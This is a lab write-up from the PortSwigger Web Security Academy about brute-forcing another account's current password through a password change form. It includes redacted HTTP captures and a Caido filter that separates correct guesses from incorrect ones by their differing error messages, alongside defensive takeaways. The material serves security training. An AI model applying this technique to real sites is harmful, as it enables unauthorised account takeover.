# Password brute-force via password change

<!-- brain:report -->
- **Platform** PortSwigger Web Security Academy
- **Source status** Documented

## Report overview

The password change form accepted a username alongside the current password
and two copies of the new password. The application exposed different failure
responses during the lab. The case ended with a successful sign-in as
`account-b` and access to the **My account** page.

## Defensive takeaways

- Identify the account from the authenticated session. A submitted `username`
  must never select another account for password verification.
- Require the current password for that account and rate-limit failed checks.
- Keep rejection messages, status codes and redirects consistent when the
  underlying difference would disclose another account's credential state.

## Defensive references

- [Login throttling and trusted client identity](../../../../defensive/techniques/login-throttling.md)
- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Password change regression checks](../../../../defensive/playbooks/login-query-review.md#review-password-changes)
- [Caido HTTP history for evidence review](../../../../defensive/tools/caido-http-history.md)
- [Burp Suite HTTP history for traffic review](../../../../defensive/tools/burp-http-history.md)

<!-- /brain:report -->

**Privacy note.** The lab summary and captures use aliases for accounts and
hosts. Passwords, session cookies and browser details have been redacted.
Content lengths reflect the original traffic.

> The lab covers a brute-force vulnerability in the password change form.
> The objective was to access the **My account** page for `account-b`.
>
> Initial lab account `account-a` with password `[REDACTED]`
>
> Second lab account `account-b`

---

## Contents

1. [Password change request](#1-capture-the-password-change-request)
2. [Failure responses](#2-review-the-failure-responses)
3. [Caido evidence](#3-review-the-caido-record)
4. [Lab completion](#4-lab-completion)

## 1. Capture the password change request

The first capture comes from the **My account** page after sign-in as
`account-a`. Inspect the form submission in Burp Suite or Caido. The body
contains `username`, `current-password`, `new-password-1` and `new-password-2`.

<!-- cmd: http -->
```http
POST /my-account/change-password HTTP/1.1
Host: lab-a.example.invalid
User-Agent: [REDACTED]
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: [REDACTED]
Accept-Encoding: gzip, deflate, br, zstd
Content-Type: application/x-www-form-urlencoded
Content-Length: 79
Origin: https://lab-a.example.invalid
Connection: keep-alive
Referer: https://lab-a.example.invalid/my-account?id=account-a
Cookie: session=[REDACTED]; session=[REDACTED]
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i

username=account-a&current-password=[REDACTED]&new-password-1=[REDACTED]&new-password-2=[REDACTED]
```

The browser supplied the account name. The presence of `username` alone
does not establish which account the server checked.

## 2. Review the failure responses

### An incorrect current password led to a redirect

In a separate failed attempt, the server redirected the browser to the login
page. The `Location` header identifies the destination.

```http
HTTP/1.1 302 Found
Location: /login
Set-Cookie: session=[REDACTED]; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Encoding: gzip
Connection: close
Content-Length: 0
```

### The form displayed a password warning

This attempt used arbitrary values in all three password fields. The two
new password fields contained different values.

<!-- cmd: http -->
```http
POST /my-account/change-password HTTP/1.1
Host: lab-b.example.invalid
User-Agent: [REDACTED]
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: [REDACTED]
Accept-Encoding: gzip, deflate, br, zstd
Content-Type: application/x-www-form-urlencoded
Content-Length: 77
Origin: https://lab-b.example.invalid
Connection: keep-alive
Referer: https://lab-b.example.invalid/my-account/
Cookie: session=[REDACTED]; session=[REDACTED]
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i

username=account-a&current-password=[REDACTED]&new-password-1=[REDACTED]&new-password-2=[REDACTED]
```

**Response excerpt**

```html
<p class=is-warning>Current password is incorrect</p>
```

The warning identifies the current password as incorrect. The excerpt
shows the message displayed on the page but omits the HTTP status code.

## 3. Review the Caido record

### Request recorded in Caido Automate

The request excerpt names `account-b`. It shows the account submitted in the
form, while the initial account page belonged to `account-a`.

<!-- cmd: http -->
```http
POST /my-account/change-password HTTP/1.1
Host: lab-b.example.invalid
Referer: https://lab-b.example.invalid/my-account/change-password

username=account-b&current-password=[REDACTED]&new-password-1=[REDACTED]&new-password-2=[REDACTED]
```

### Recorded results

The following HTTPQL filter appears in the review of the completed Caido run.

```text
resp.body.ncont:"Current password is incorrect"
```

The matching entry contained the following form body. A filtered result
alone cannot confirm that a sign-in succeeded.

```text
username=account-b&current-password=[REDACTED]&new-password-1=[REDACTED]&new-password-2=[REDACTED]
```

## 4. Lab completion

Signing in as `account-b` with the recorded password and opening the
**My account** page completed the lab. This confirmed account access.
The record contains no evidence of a change to the stored password.

## Related notes

- [Password reset and change flaws](../../../techniques/creds/password-reset-flaws.md)
- [Login throttling and lockout failures](../../../techniques/creds/login-throttling-failures.md)
- [Authentication cases without a standalone script](../../../scripts/login-username-enumeration/README.md#recorded-cases-without-a-script)
